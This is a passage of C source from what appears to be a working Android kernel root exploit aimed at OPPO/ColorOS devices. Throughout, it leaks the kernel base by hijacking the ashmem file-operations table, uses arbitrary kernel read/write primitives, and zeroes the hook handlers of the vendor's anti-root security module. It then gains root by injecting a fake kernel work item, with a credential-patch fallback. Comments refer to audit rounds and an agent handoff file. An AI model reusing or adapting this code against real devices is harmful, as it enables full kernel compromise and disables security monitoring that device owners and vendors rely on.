   * Publish the resolved offset so refresh_fake_fops_text() fills the same
   * slot the real table uses (AUDIT L1).
   */
  if (show_off_used != (int)fops_show_fdinfo_off) {
    pr_info("leak_kb: fake fops show_fdinfo slot moved 0x%zx -> 0x%x\n",
            fops_show_fdinfo_off, show_off_used);
    fsync(STDERR_FILENO);
    fops_show_fdinfo_off = (size_t)show_off_used;
  }

  pr_info("leak_kb open=%016llx ioctl=%016llx mmap=%016llx release=%016llx "
          "show=%016llx alias=%016zx\n",
          (unsigned long long)kaslr_open_ptr,
          (unsigned long long)kaslr_ioctl_ptr,
          (unsigned long long)kaslr_mmap_ptr,
          (unsigned long long)kaslr_release_ptr,
          (unsigned long long)kaslr_show_fdinfo_ptr, kaslr_fops_alias);

  /*
   * Core slots must be kernel text. show_fdinfo may be NULL on some builds
   * (PKJ110 live: open/ioctl/mmap/release valid, show=0).
   */
  if (!is_kernel_ptr(kaslr_open_ptr) || !is_kernel_ptr(kaslr_ioctl_ptr) ||
      !is_kernel_ptr(kaslr_mmap_ptr) || !is_kernel_ptr(kaslr_release_ptr)) {
    kaslr_step = 1;
    pr_warning("leak_kb step=1 non-kernel ptrs\n");
    return 0;
  }
  if (kaslr_show_fdinfo_ptr && !is_kernel_ptr(kaslr_show_fdinfo_ptr)) {
    kaslr_step = 1;
    pr_warning("leak_kb step=1 show_fdinfo bad ptr\n");
    return 0;
  }

  /* True base from fops OPEN slot (overrides FORCE/perf guess). */
  {
    uint64_t base_from_open =
        kaslr_open_ptr - (ASHMEM_OPEN - KIMAGE_TEXT_BASE);
    kaslr_base = base_from_open;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    kaslr_done = 1;
  }
  kaslr_expected_ioctl = text_addr(ASHMEM_IOCTL);
  kaslr_expected_mmap = text_addr(ASHMEM_MMAP);
  kaslr_expected_release = text_addr(ASHMEM_RELEASE);
  kaslr_expected_show_fdinfo = text_addr(ASHMEM_SHOW_FDINFO);

  {
    int abs_ok =
        (kaslr_ioctl_ptr == kaslr_expected_ioctl &&
         kaslr_mmap_ptr == kaslr_expected_mmap &&
         kaslr_release_ptr == kaslr_expected_release &&
         (!kaslr_show_fdinfo_ptr ||
          kaslr_show_fdinfo_ptr == kaslr_expected_show_fdinfo));
    if (!abs_ok) {
      int64_t d_io = (int64_t)(kaslr_ioctl_ptr - kaslr_open_ptr);
      int64_t d_mm = (int64_t)(kaslr_mmap_ptr - kaslr_open_ptr);
      int64_t d_re = (int64_t)(kaslr_release_ptr - kaslr_open_ptr);
      int64_t e_io = (int64_t)(ASHMEM_IOCTL - ASHMEM_OPEN);
      int64_t e_mm = (int64_t)(ASHMEM_MMAP - ASHMEM_OPEN);
      int64_t e_re = (int64_t)(ASHMEM_RELEASE - ASHMEM_OPEN);
      pr_warning("leak_kb step=2 abs mismatch open_base=%016zx "
                 "d_io=%lld want=%lld d_mm=%lld want=%lld d_re=%lld want=%lld\n",
                 kaslr_base, (long long)d_io, (long long)e_io, (long long)d_mm,
                 (long long)e_mm, (long long)d_re, (long long)e_re);
      if (d_io == e_io && d_mm == e_mm && d_re == e_re) {
        pr_info("leak_kb soft-OK via open_ptr+delta (base=%016zx)\n",
                   kaslr_base);
      } else {
        kaslr_done = 0;
        kaslr_step = 2;
        return 0;
      }
    }
  }

  if (!refresh_fake_fops_text(fd)) {
    kaslr_done = 0;
    kaslr_step = 3;
    pr_warning("leak_kb step=3 refresh_fake_fops_text failed\n");
    return 0;
  }

  kaslr_step = 0;
  pr_info("leak_kb OK base=%016zx slide=%016zx\n", kaslr_base, kaslr_slide);
  return 1;
}

static int hexnib(int c) {
  if (c >= '0' && c <= '9') return c - '0';
  if (c >= 'a' && c <= 'f') return c - 'a' + 10;
  if (c >= 'A' && c <= 'F') return c - 'A' + 10;
  return -1;
}

/* parse "xxxxxxxx-xxxx-..." into 16 bytes; returns 0 on success */
static int parse_uuid_view(const char *v, unsigned char *out) {
  int n = 0;
  for (const char *p = v; *p && n < 32; p++) {
    if (*p == '-') continue;
    int hi = hexnib(p[0]);
    int lo = p[1] ? hexnib(p[1]) : -1;
    if (hi < 0 || lo < 0) return -1;
    out[n / 2] = (unsigned char)((hi << 4) | lo);
    n += 2;
    p++;
  }
  return n == 32 ? 0 : -1;
}

int slide_bootid_verified = 1;
uintptr_t slide_topo_parent = 0;
uintptr_t slide_topo_left = 0;

/* Read /proc boot_id into a NUL-terminated buffer; return 1 iff it has valid v4
 * UUID shape. Pure userspace read, never exits, never writes kernel memory. */
static int read_proc_bootid_view(char *buf, size_t bufsz) {
  memset(buf, 0, bufsz);
  int pfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (pfd < 0) return 0;
  ssize_t n = read(pfd, buf, bufsz - 1);
  close(pfd);
  if (n <= 0) {
    buf[0] = '\0';
    return 0;
  }
  buf[n] = '\0';
  return (buf[0] != '\0' && strlen(buf) >= 36 && buf[14] == '4' &&
          (buf[19] == '8' || buf[19] == '9' || buf[19] == 'a' ||
           buf[19] == 'b' || buf[19] == 'A' || buf[19] == 'B'));
}

int restore_slide_boot_id(int fd) {
  /* Verified target model (vmlinux rb_erase disasm + live boot_id bytes):
   * slide rb_node has pc=P, rb_right=0, rb_left=L (default P=SLIDE_LOGGERS_0_1
   * at 0x2102698 = loggers[0][1]; L=SLIDE_BOOTID_DATA at 0x22294e8 =
   * random_table[4].data render slot). rb_erase executes:
   *   store 1: *L = P            -> random_table[4].data = P
   *   store 2: *(P + 8) = L      -> loggers[1][0] (0x21026a0, orig NULL) = L
   * *P (loggers[0][1] at 0x2102698) still holds &nfulnl_logger — NEVER write it.
   * Uses P0 physmap aliases (compile-time constants, KASLR-independent) and an
   * already-open fake-fops fd whose file->f_op stays bound after misc.fops
   * restore. Read-only fast path performs ZERO writes when already clean.
   * Bounded retries (<=8, 20ms gap) abort immediately on EINTR (2s SIGALRM
   * timeout = hung primitive, not a race). Never exits. */
  if (fd < 0) {
    pr_warning("slide boot_id repair: invalid fd=%d (skipping)\n", fd);
    return 0;
  }
  unsigned char uu[16] = {0};
  int have_snapshot = slide_true_bootid_len >= 36 &&
                      parse_uuid_view(slide_true_bootid, uu) == 0;
  char view0[64];
  int view0_valid = read_proc_bootid_view(view0, sizeof(view0));

  const uintptr_t render_slot = (uintptr_t)SLIDE_BOOTID_DATA;
  const uintptr_t sysctl_bootid = (uintptr_t)SLIDE_SYSCTL_BOOTID;
  const uint64_t want_render = (uint64_t)(uintptr_t)SLIDE_SYSCTL_BOOTID;
  const uintptr_t parent_p = slide_topo_parent ? slide_topo_parent
                                               : (uintptr_t)SLIDE_LOGGERS_0_1;
  const uintptr_t left_l = slide_topo_left ? slide_topo_left
                                           : (uintptr_t)SLIDE_BOOTID_DATA;
  const uintptr_t second_slot = parent_p + 8; /* *(P+8), e.g. loggers[1][0] */
  const int second_default_ok = (parent_p == (uintptr_t)SLIDE_LOGGERS_0_1);
  const int left_touched_buf = (left_l == (uintptr_t)SLIDE_RANDOM_BOOT_ID_DATA);

  uint64_t cur_render = 0, cur_second = ~0ULL;
  unsigned char cur_uu[16] = {0};
  int r_render = (int)configfs_read_once(fd, render_slot, &cur_render, 8);
  int r_second = (int)configfs_read_once(fd, second_slot, &cur_second, 8);
  int r_uu = -1;
  if (have_snapshot)
    r_uu = (int)configfs_read_once(fd, sysctl_bootid, cur_uu, sizeof(cur_uu));

  int ok_render = (r_render == 8 && cur_render == want_render);
  int ok_second = (second_default_ok && r_second == 8 && cur_second == 0);
  int ok_uu = have_snapshot
      ? (r_uu == (int)sizeof(cur_uu) && memcmp(cur_uu, uu, sizeof(uu)) == 0)
      : !left_touched_buf;

  /* Read-only fast path: all targets verified already clean -> zero writes. */
  int view0_ok = have_snapshot
      ? (view0_valid && strncmp(view0, slide_true_bootid, 36) == 0)
      : view0_valid;
  if (ok_render && ok_second && ok_uu && view0_ok) {
    slide_bootid_verified = 1;
    pr_info("slide boot_id verify OK (read-only, zero writes) render=%016llx "
            "second=%016llx\n",
            (unsigned long long)cur_render, (unsigned long long)cur_second);
    pr_success("【boot_id修复】fixed=3 final=1\n");
    return 1;
  }

  if (!second_default_ok) {
    pr_warning("slide boot_id repair: non-default slide parent P=%016zx — "
               "refusing blind write to P+8=%016zx; repair UNCONFIRMED, "
               "normal REBOOT required\n",
               (size_t)parent_p, (size_t)second_slot);
  }
  pr_info("slide boot_id repair writing mismatched slots: view=[%s] "
          "have_snap=%d ok_r=%d ok_s=%d ok_uu=%d cur_second=%016llx\n",
          view0, have_snapshot, ok_render, ok_second, ok_uu,
          (unsigned long long)cur_second);

  /* Step A: restore sysctl_bootid 16B UUID buffer FIRST (before render_slot
   * points to it). Only when snapshot is available to write exact bytes. */
  if (have_snapshot && !ok_uu) {
    unsigned char chk_uu[16];
    for (int t = 0; t < 8 && !ok_uu; t++) {
      if (t > 0) usleep(20000);
      errno = 0;
      ssize_t w = configfs_write_once(fd, sysctl_bootid, uu, sizeof(uu));
      int we = errno;
      memset(chk_uu, 0, sizeof(chk_uu));
      errno = 0;
      ssize_t r = configfs_read_once(fd, sysctl_bootid, chk_uu, sizeof(chk_uu));
      int re = errno;
      ok_uu = (w == (ssize_t)sizeof(uu) && r == (ssize_t)sizeof(chk_uu) &&
               memcmp(chk_uu, uu, sizeof(uu)) == 0);
      if (ok_uu) break;
      if ((w < 0 && we == EINTR) || (r < 0 && re == EINTR)) {
        pr_warning("slide sysctl_bootid write/read EINTR — aborting retries\n");
        break;
      }
    }
    pr_info("slide boot_id sysctl_bootid restored ok=%d\n", ok_uu);
  }

  /* Step B: zero second_slot (*(P+8) = loggers[1][0] in default topology). */
  if (!ok_second && second_default_ok) {
    for (int t = 0; t < 8 && !ok_second; t++) {
      if (t > 0) usleep(20000);
      uint64_t zero = 0;
      errno = 0;
      ssize_t w = configfs_write_once(fd, second_slot, &zero, 8);
      int we = errno;
      uint64_t chk_s = ~0ULL;
      errno = 0;
      ssize_t r = configfs_read_once(fd, second_slot, &chk_s, 8);
      int re = errno;
      ok_second = (w == 8 && r == 8 && chk_s == 0);
      if (ok_second) break;
      if ((w < 0 && we == EINTR) || (r < 0 && re == EINTR)) {
        pr_warning("slide loggers[1][0] clear EINTR — aborting retries\n");
        break;
      }
    }
  }

  /* Step C: restore render_slot <- &sysctl_bootid (P0 alias of same bytes). */
  if (!ok_render) {
    for (int t = 0; t < 8 && !ok_render; t++) {
      if (t > 0) usleep(20000);
      errno = 0;
      ssize_t w = configfs_write_once(fd, render_slot, &want_render, 8);
      int we = errno;
      uint64_t chk_r = 0;
      errno = 0;
      ssize_t r = configfs_read_once(fd, render_slot, &chk_r, 8);
      int re = errno;
      ok_render = (w == 8 && r == 8 && chk_r == want_render);
      if (ok_render) break;
      if ((w < 0 && we == EINTR) || (r < 0 && re == EINTR)) {
        pr_warning("slide render_slot write EINTR — aborting retries\n");
        break;
      }
    }
  }

  char view2[64];
  int view2_valid = read_proc_bootid_view(view2, sizeof(view2));
  int text_ok = have_snapshot
      ? (view2_valid && strncmp(view2, slide_true_bootid, 36) == 0)
      : view2_valid;
  int final_ok = (ok_render && ok_second && ok_uu && text_ok) ? 1 : 0;
  int fixed = (ok_second ? 1 : 0) + (ok_render ? 1 : 0) + (ok_uu ? 1 : 0);

  if (!text_ok) {
    pr_warning("slide boot_id /proc re-read UNCONFIRMED: view2=[%s] vs %s\n",
               view2, have_snapshot ? slide_true_bootid : "(no snapshot)");
  } else if (!final_ok) {
    pr_warning("slide boot_id slot repair incomplete: ok_render=%d "
               "ok_loggers10=%d ok_uu=%d (fixed=%d/3)\n",
               ok_render, ok_second, ok_uu, fixed);
  }
  slide_bootid_verified = final_ok ? 1 : 0;
  pr_success("【boot_id修复】fixed=%d final=%d\n", fixed, final_ok);
  return final_ok;
}

/*
 * Swordfish prop mitigation is OPT-IN. Live bisection run183-189
 * (AGENT-HANDOFF §3C) proved the historical app crashes came from slide
 * loggers[1]/boot_id corruption (fixed by restore_slide_boot_id), NOT from
 * secureguard neutralization or Swordfish=1; verification/08-ksu-v3.3.1-sync.md
 * later confirmed apps cold-start fine with props at 1/1. So when mitigation
 * is OFF we emit an informational line only — no H-1 marker and no
 * REBOOT REQUIRED string.
 */
static void warn_h1_swordfish_mitigation_off(int sg_ok) {
  pr_info("[*] Swordfish prop mitigation not requested — leaving "
          "persist.sys.swordfish.* unchanged (sg_ok=%d; app safety depends on "
          "boot_id/loggers repair and SELinux enforcing, not these props)\n",
          sg_ok);
  fsync(STDERR_FILENO);
}

int install_child_root(int fd) {
  /*
   * pipe_physrw is REQUIRED: configfs arb-RW (via copy_to_iter) triggers
   * HARDENED_USERCOPY / KASAN_HW_TAGS panic on slab objects (task_struct,
   * cred). pipe_physrw goes through splice/page_cache, bypassing that check.
   */
  pr_success("【5/7 pipe物理读写】开始\n");
  fsync(STDERR_FILENO);
  int pipe_ok = install_pipe_physrw(fd);
  fsync(STDERR_FILENO);
  if (!pipe_ok) {
    /*
     * AUDIT C-3 (round 2, 2026-12-05): pr_error() here exited the process from
     * inside try_cfi_stage, i.e. with *ashmem_misc.fops still == fake_fops, and
     * it also made the PIPE_MAX_ATTEMPTS retry ladder unreachable. Return 0 so
     * the caller retries / falls through to the verified restore.
     */
    pr_warning("【失败 5/7 pipe物理读写】安装失败 — 返回给调用方重试/恢复\n");
    fsync(STDERR_FILENO);
    return 0;
  }
  pr_success("【5/7 pipe物理读写】成功\n");
  /* Neutralize the OPPO oplus_secure_guard_new anti-root module FIRST:
   * it hooks execveat + set*uid/gid via kprobes and kills suspicious
   * processes (the KSU daemon re-exec, newly spawned root apps) and
   * reports to qsguard. Zero its kprobe/kretprobe handler pointers so
   * every hook becomes a no-op — before the UMH spawns anything. */
  /* Track whether secureguard neutralization ran and succeeded (logged for
   * diagnostics; props state is no longer treated as an H-1 hazard). */
  int sg_attempted = 0;
  int sg_ok = 0;
  {
    char *nosg = getenv("GHOSTLOCK_NO_SECUREGUARD");
    if (!(nosg && nosg[0] == '1')) {
      pr_success("【6/7 secureguard中和】开始\n");
      fsync(STDERR_FILENO);
      sg_attempted = 1;
      sg_ok = neutralize_secureguard(fd);
      if (sg_ok) {
        pr_success("【6/7 secureguard中和】成功\n");
      } else {
        pr_warning("【6/7 secureguard中和】失败 zeroed=0\n");
      }
      fsync(STDERR_FILENO);
    }
  }
  /* UMH root FIRST (JoinChang ghostlock parity): inject a fake
   * work_struct into system_unbound_wq — the kernel forks our script
   * with ROOT creds. No credential patching, no setuid/setenforce
   * syscall → the ColorOS anti-root hook never sets the tamper tag
   * (no watchdog reboot, no newly-spawned-app kills). Fall back to the
   * cred-patch path only if UMH fails. GHOSTLOCK_NO_UMH=1 forces the
   * old path. */
  {
    char *noumh = getenv("GHOSTLOCK_NO_UMH");
    if (!(noumh && noumh[0] == '1')) {
      int ur = install_umh_root(fd);
      /* round 30 (H-2): ur==1 = script RESULT seen and enforce matched;
       * ur==2 = kernel execve succeeded but RESULT was NOT confirmed in the
       * bounded wait. Both mean the script owns the root path, so the
       * cred-patch fallback MUST NOT run; only ur==1 is success.
       * try_cfi_stage() still restores *ashmem_misc.fops for either, and
       * main.c decides the verdict from umh_root_verified. */
      if (ur == 1 || ur == 2) {
        umh_root_done = 1;
        if (ur == 1) {
          umh_root_verified = 1;
          pr_success("【7/7 获取ROOT】成功\n");
        } else {
          umh_root_verified = 0;
          pr_warning("UMH execve succeeded but RESULT unconfirmed — NOT "
                     "counting as root success (umh_root_verified=0)\n");
        }
        fsync(STDERR_FILENO);
        /* Swordfish prop watcher gate (opt-in GHOSTLOCK_SWORDFISH=1 only):
         * predicate): runs only when GHOSTLOCK_SWORDFISH is exactly "1" and
         * GHOSTLOCK_NO_SWORDFISH does not start with '1'. For ur==2 the root
         * script may still be running, so forking the detached watcher is
         * still useful (it only retries setprop); it does NOT upgrade ur==2
         * to success. If it will not run and secureguard was attempted, warn
         * that the props may remain 1. */
        {
          char *sf_env = getenv("GHOSTLOCK_SWORDFISH");
          char *nosf_env = getenv("GHOSTLOCK_NO_SWORDFISH");
          int sf_watch_on = sf_env && strcmp(sf_env, "1") == 0 &&
                            !(nosf_env && nosf_env[0] == '1');
          if (sf_watch_on) {
            fork_swordfish_watcher();
          } else if (sg_attempted) {
            warn_h1_swordfish_mitigation_off(sg_ok);
          }
        }
        return 1;
      }
      if (ur == 0) {
        /*
         * AUDIT C-3 (round 2, 2026-12-05): pr_error() here (exit -1) made the
         * "回退 cred patch" fallback below unreachable — the message lied — and
         * it exited from inside try_cfi_stage with the fake fops table installed.
         * Warn and actually fall through to install_android_root().
         */
        pr_warning("【失败 7/7 获取ROOT】UMH 注入失败，回退 cred patch\n");
      } else {
        /* Defensive: unknown return from install_umh_root — by contract no
         * root path was taken, so treat it like injection failure. */
        pr_warning("【失败 7/7 获取ROOT】install_umh_root 返回未知值 %d — 回退 cred patch\n",
                   ur);
      }
      fsync(STDERR_FILENO);
    } else {
      pr_warning("【7/7 获取ROOT】跳过，改用备用方式\n");
      fsync(STDERR_FILENO);
    }
  }
  /* round 32 (UMH-F1): a failed UMH injection may have left fake work / a
   * linked worklist head / bumped pwq counters on the sprayed page. Never
   * reuse that page and never fall through to the cred patch while it is
   * dirty: stop here and let try_cfi_stage() undo the fops table. */
  if (umh_page_dirty) {
    pr_warning("[!] UMH page dirty — sprayed workqueue page not provably "
               "clean; refusing cred-patch fallback. REBOOT REQUIRED.\n");
    fsync(STDERR_FILENO);
    return 0;
  }
  /* Fallback root path, reachable only with dirty==0: pre-link ur==0 (clean
   * rollback) or GHOSTLOCK_NO_UMH=1. No UMH script / Swordfish watcher ran
   * this run. If secureguard was attempted, props are unchanged — H-1 warn. */
  if (sg_attempted) {
    warn_h1_swordfish_mitigation_off(sg_ok);
  }
  return install_android_root(fd);
}

/* AUDIT R42 (C): 真表判定屏蔽颜色位，同时接受 p0_data_alias 与 canon_addr。 */
static int fops_is_real_table(uint64_t val) {
  uint64_t v = val & FOPS_PTR_MASK;
  if (v == (p0_data_alias(ASHMEM_FOPS) & FOPS_PTR_MASK)) {
    return 1;
  }
  if (kaslr_done && v == (canon_addr(ASHMEM_FOPS) & FOPS_PTR_MASK)) {
    return 1;
  }
  return 0;
}

int try_cfi_stage(void) {
  cfi_attempts++;
  /* Granular crash localization (run127-132: panic between RETURN and
   * "cfi pre_rb" with SKIP_CFI alive). fsync each step: panic discards
   * buffered stderr. */
  pr_success("【4/7 CFI验证】开始\n");
  fsync(STDERR_FILENO);
  /*
   * AUDIT C-4 (2026-12-05): we ONLY reach here because the PI walk already
   * installed *ashmem_misc.fops = fake_fops. If we cannot open the ashmem
   * device we have no configfs write primitive, so the fake table cannot be
   * restored from here. Retry the open (it is transiently flaky under memory
   * pressure) and, if it still fails, mark the stage dirty so the caller
   * must NOT respray/replace the page the live fops pointer refers to.
   */
  int fd = -1;
  for (int i = 0; i < 50; i++) {
    fd = open_ashmem_device();
    if (fd >= 0) {
      break;
    }
    usleep(100000);
  }
  pr_info("cfi step1: open ret=%d errno=%d\n", fd, fd < 0 ? errno : 0);
  fsync(STDERR_FILENO);
  int dirty = 0;

  if (fd < 0) {
    cfi_last_step = 11;
    cfi_last_errno = errno;
    /*
     * No arb-write fd => we cannot restore *ashmem_misc.fops, and the PI walk
     * already installed it. AUDIT C-3 (round 2, 2026-12-05): this used to call
     * pr_error() (exit) right here, so the dirty flag it set was pointless and
     * the process died leaving the kernel with a dangling table. Park instead.
     */
    cfi_dirty_seen = 1;
    pr_warning("cfi: cannot open ashmem to restore fake fops (%d tries) — "
               "page must not be resprayed\n", 50);
    fsync(STDERR_FILENO);
    park_forever("cannot open /dev/ashmem to restore *ashmem_misc.fops after "
                 "the PI walk installed the fake table.");
    return 0; /* unreachable */
  }

  uintptr_t misc_fops = data_addr(ASHMEM_MISC_FOPS);
  uint64_t pre_fops = 0;
  pr_info("cfi step2: pread misc_fops=%016zx len=8\n", (size_t)misc_fops);
  fsync(STDERR_FILENO);
  ssize_t pre_rb = configfs_read_once(
      fd, misc_fops, &pre_fops, sizeof(pre_fops));
  pr_info("cfi pre_rb=%zd pre_fops=%016llx want_fake=%016zx misc_p0=%016zx "
          "parent=%016zx right=%016zx\n",
          pre_rb, (unsigned long long)pre_fops, fake_fops, misc_fops,
          fake_parent, fake_right);
  if (pre_rb != (ssize_t)sizeof(pre_fops)) {
    /*
     * AUDIT C-5 (2026-12-05): a failed READ does not mean the hijack is
     * absent — the previous stage already wrote it. Treat "cannot verify"
     * as dirty so the fail path still attempts a restore.
     */
    fops_before = pre_fops;
    cfi_last_step = 4;
    cfi_last_errno = errno;
    dirty = 1;
    cfi_dirty_seen = 1;
    goto fail;
  }
  /*
   * AUDIT A-6 (round 25, 2026-12-12): the low 2 bits of the slot carry the
   * rbtree colour (see the left-write comment in prepare_pselect_fdsets:
   * "*left = parent|color"), and main.c stores fake_fops | color. Comparing
   * the tagged word with a bare fake_fops misclassified a coloured install
   * as "not hijacked", which then skipped the ENTIRE restore path. Mask the
   * colour bits; fops_before keeps the exact observed word below.
   */
  if ((pre_fops & ~3ULL) != (fake_fops & ~3ULL)) {
    /* Genuinely not hijacked: nothing to restore, respray is safe. */
    fops_before = pre_fops;
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }
  /* AUDIT R42 (B): pre_rb==8 且槽位确为假表，已验证 fd 的 f_op 可用；赋值给
   * g_fake_fops_fd 供恢复屏障复用。替换旧 fd 时先关旧 fd，不指向已关闭 fd。 */
  if (g_fake_fops_fd >= 0 && g_fake_fops_fd != fd) {
    close(g_fake_fops_fd);
  }
  g_fake_fops_fd = fd;

  /*
   * AUDIT A-7 (round 25, 2026-12-12): PROVEN hijack — the slot above was
   * read back equal to fake_fops, so the kernel is pointing at our sprayed
   * page RIGHT NOW. This must be recorded as dirty HERE, on the observation,
   * not later after the next configfs write succeeds: configfs_write_once()
   * returns short on its 2s SIGALRM EINTR, and the old code only set
   * dirty/cfi_dirty_seen/misc_fops_maybe_fake after that write (see the
   * n != sizeof(payload) branch below). A short write therefore did
   * `goto fail` with dirty == 0, skipping the whole restore/park block, while
   * misc_fops_maybe_fake == 0 made main.c's restore_real_fops_or_park()
   * return immediately → process exits with the kernel still pointing at the
   * sprayed page. Invariant: flag on observation, not on write success.
   */
  dirty = 1;
  cfi_dirty_seen = 1;
  misc_fops_maybe_fake = 1;

  char payload[] = "CFI_FRIENDLY_CONFIGFS_BIN_WRITE_OK";
  ssize_t n =
    configfs_write_once(fd, binwrite_target, payload, sizeof(payload));
  pr_info("cfi write ret=%zd errno=%d\n", n, errno);
  if (n != (ssize_t)sizeof(payload)) {
    cfi_last_step = 1;
    cfi_last_errno = errno;
    goto fail;
  }
  dirty = 1;
  cfi_dirty_seen = 1;

  if (!repair_fake_fops_llseek(fd)) {
    cfi_last_step = 2;
    cfi_last_errno = errno;
    goto fail;
  }

  char readback[sizeof(payload)];
  memset(readback, 0, sizeof(readback));
  ssize_t r =
    configfs_read_once(fd, binwrite_target, readback, sizeof(readback));
  pr_info("cfi read ret=%zd errno=%d\n", r, errno);
  if (r != (ssize_t)sizeof(readback) ||
      memcmp(readback, payload, sizeof(payload)) != 0) {
    cfi_last_step = 3;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t before = 0;
  ssize_t rb = configfs_read_once(fd, misc_fops, &before, sizeof(before));
  fops_before = before;
  /* AUDIT R42 (C1): misc.fops 低位含颜色位，比较假表必须掩码。 */
  if (rb != (ssize_t)sizeof(before) ||
      (before & FOPS_PTR_MASK) != (fake_fops & FOPS_PTR_MASK)) {
    cfi_last_step = 4;
    cfi_last_errno = errno;
    goto fail;
  }

  if (!restore_slide_boot_id(fd)) {
    /* Pass 1 unconfirmed: continue root stage, then re-verify again after
     * install_child_root (pass 2) and in main.c final gate (pass 3). Only
     * pass 3 can block clean success; here never goto fail / exit. */
    pr_warning("cfi: slide boot_id restore pass 1 unconfirmed — will retry "
               "after root stage and before verdict\n");
    fsync(STDERR_FILENO);
  }

  if (!leak_kernel_base(fd)) {
    cfi_last_step = 9;
    cfi_last_errno = errno;
    goto fail;
  }
  pr_info("cfi: leak_kb OK → pipe physrw (attempts<=%d)\n", PIPE_MAX_ATTEMPTS);
  fsync(STDERR_FILENO);

  int installed = 0;
  pipe_stage_attempts = 0;
  for (int attempt = 0; attempt < PIPE_MAX_ATTEMPTS; attempt++) {
    /* round 32 (UMH-F1): a dirty UMH page must never be reused (no respray /
     * no reset_pipe_attempt); break the retry ladder and go to fail: restore. */
    if (umh_page_dirty) {
      break;
    }
    pipe_stage_attempts++;
    pr_info("cfi: install_child_root attempt=%d/%d\n", attempt + 1,
            PIPE_MAX_ATTEMPTS);
    fsync(STDERR_FILENO);
    if (attempt != 0) {
      reset_pipe_attempt();
    }
    if (install_child_root(fd)) {
      installed = 1;
      break;
    }
    if (umh_page_dirty) {
      pr_warning("cfi: UMH page dirty — stop retry ladder (no page reuse / "
                 "no cred-patch fallback); REBOOT REQUIRED\n");
      fsync(STDERR_FILENO);
      break;
    }
    pr_warning("cfi: install_child_root fail attempt=%d physrw r/w=%d/%d "
               "r64/w64=%d/%d cache_gate=%d\n",
               attempt + 1, physrw_read_ok, physrw_write_ok, physrw_read64_ok,
               physrw_write64_ok, pipe_cache_gate_ok);
    fsync(STDERR_FILENO);
    if (pipe_cache_gate_ok && physrw_read_ok && physrw_write_ok &&
        physrw_read64_ok && physrw_write64_ok) {
      break;
    }
  }

  if (!installed) {
    /*
     * AUDIT C-3 (round 2, 2026-12-05): pr_error() here (exit -1) made the
     * `goto fail` below dead code, so the pipe/root-stage failure — the single
     * most likely failure — skipped the verified restore in the fail: block and
     * exited with *misc.fops still pointing at the sprayed page.
     * Warn and fall through so fail: can do its job.
     */
    cfi_last_step = 8;
    cfi_last_errno = errno;
    pr_warning("cfi: pipe/root stage failed after %d attempts — restoring "
               "*ashmem_misc.fops via the fail path\n", pipe_stage_attempts);
    fsync(STDERR_FILENO);
    goto fail;
  }

  /* Pass 2: re-verify slide boot_id/loggers repair after UMH/root succeeded,
   * while fake-fops fd is open and pipe physrw is live. Idempotent. */
  if (!restore_slide_boot_id(fd)) {
    pr_warning("cfi: slide boot_id restore pass 2 (post-root) unconfirmed — "
               "main.c final gate will decide\n");
    fsync(STDERR_FILENO);
  }

  uint64_t original_fops = canon_addr(ASHMEM_FOPS);
  ssize_t restore = configfs_write_once(
      fd, misc_fops, &original_fops, sizeof(original_fops));
  if (restore != (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 5;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  // AUDIT R42 (C1): 恢复真表比较同样掩颜色位并兼容 p0/canonical 别名。
  if (ra != (ssize_t)sizeof(after) || !fops_is_real_table(after)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }
  /* AUDIT R42 (C2): misc.fops 已验证恢复为真表——此后即便 owner 清零失败
   * 返回 0，也非 dirty 返回，不得再让主线程重复走 dirty 恢复。 */
  misc_fops_maybe_fake = 0;
  dirty = 0;

  uint64_t null_owner = 0;
  ssize_t owner =
    configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  /* AUDIT R42 (B): fd 归 g_fake_fops_fd 持有则保持打开，供后续恢复屏障使用。 */
  if (fd != g_fake_fops_fd) {
    if (close(fd) != 0) {
      pr_info("try_cfi close errno=%d (non-fatal)\n", errno);
    }
  }
  if (owner == (ssize_t)sizeof(null_owner) &&
      restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    pr_success("【4/7 CFI验证】成功\n");
    atomic_store(&cfi_stage_done, 1);
    misc_fops_maybe_fake = 0; /* verified + restored */
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail: ; /* C 语法兼容：标签后先接空语句再声明变量 */
  /* AUDIT R42 (B): fail 恢复优先使用已验证的 g_fake_fops_fd；若当前 fd 即该
   * 假 fd 则继续使用，绝不关闭仍由 g_fake_fops_fd 引用的描述符。 */
  int wfd = g_fake_fops_fd >= 0 ? g_fake_fops_fd : fd;
  /*
   * AUDIT A-4 (round 21, 2026-12-12): the slide stage overwrites the boot_id
   * sysctl render slot during pselect — that is how the KASLR leak works — so
   * /proc/sys/kernel/random/boot_id is already polluted the moment the hijack
   * lands. The repair used to live ONLY on the success path (the
   * restore_slide_boot_id() call above, just before leak_kernel_base()), so
   * EVERY `goto fail` skipped it. That is the 2026-12-12 on-device incident:
   * the slide route never reached the success path, the repair never ran, and
   * boot_id stayed full of kernel-pointer bytes
   * (00000000-0000-0000-e894-222a80ffffff) — every newly forked process
   * crashes until the device is rebooted.
   *
   * Repair it HERE too, and specifically BEFORE any park_forever() below, so
   * that even the "both fops encodings failed, the kernel is still pointing at
   * our page" branch leaves a clean boot_id behind. A reboot would also fix
   * boot_id, but we must not depend on the operator actually rebooting.
   *
   * Deliberately NON-FATAL: a failed repair must not change the control flow.
   * A polluted boot_id is bad, a half-restored fops table is fatal, so the
   * fops restore below always runs and owns the restore/park decision (no
   * goto here on purpose). Placing the call first is safe for the write
   * primitive: configfs_write_once() operates through THIS already-open fd
   * (f_op was captured at open time), it does not depend on
   * *ashmem_misc.fops still being hijacked, and both writes (loggers[1] and
   * the render slot) are plain 8-byte stores. If the repair cannot confirm,
   * restore_slide_boot_id() simply returns 0 — it never exits. It uses a
   * read-only fast path when all slots already verify clean (zero writes)
   * and bounded write+readback retries only on mismatched slots.
   *
   * fd is guaranteed valid here: every `goto fail` sits after the `fd < 0`
   * park at the top of this function.
   */
  if (!restore_slide_boot_id(wfd)) {
